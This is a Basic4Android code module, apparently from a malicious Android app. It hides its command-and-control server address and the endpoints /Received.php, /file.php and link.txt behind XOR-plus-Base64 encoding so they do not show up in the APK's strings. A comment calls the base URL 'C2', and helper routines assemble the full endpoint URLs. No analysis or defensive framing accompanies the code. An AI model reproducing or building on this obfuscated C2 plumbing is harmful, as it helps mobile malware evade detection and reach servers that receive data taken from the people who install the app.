B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=StaticCode
Version=12.8
@EndOfDesignText@
Sub Process_Globals
	' XOR(key) then Base64 — plaintext never stored in APK strings
	Private Const ENC_BASE As String = "JR0XGxZDYkAeGwQvCBFZUVciARkaCyhG"
	Private Const ENC_RECV As String = "YjsGCAAQOwoRXRUlGQ=="   ' /Received.php
	Private Const ENC_FILE As String = "Yg8KBwBXPQcF"         ' /file.php
	Private Const ENC_LINK As String = "IQANAEsNNRs="         ' link.txt
	Private Const KEY As String = "MickeyMouse"
End Sub

Private Sub XorDecode(enc As String) As String
	Dim su As StringUtils
	Dim raw() As Byte = su.DecodeBase64(enc)
	Dim keyb() As Byte = KEY.GetBytes("UTF-8")
	Dim out(raw.Length - 1) As Byte
	Dim i As Int
	For i = 0 To raw.Length - 1
		out(i) = Bit.Xor(raw(i), keyb(i Mod keyb.Length))
	Next
	Return BytesToString(out, 0, out.Length, "UTF-8")
End Sub

' C2 base URL (https://host/)
Public Sub GetLink As String
	Return XorDecode(ENC_BASE)
End Sub

Public Sub PathReceived As String
	Return XorDecode(ENC_RECV)
End Sub

Public Sub PathFile As String
	Return XorDecode(ENC_FILE)
End Sub

Public Sub PathLinkTxt As String
	Return XorDecode(ENC_LINK)
End Sub

' Full endpoints
Public Sub UrlReceived(sudoport As String) As String
	Return GetLink & "/" & sudoport & PathReceived
End Sub

Public Sub UrlFile(sudoport As String) As String
	Return GetLink & "/" & sudoport & PathFile
End Sub

Public Sub UrlLinkTxt(sudoport As String) As String
	Return GetLink & "/" & sudoport & "/" & PathLinkTxt
End Sub
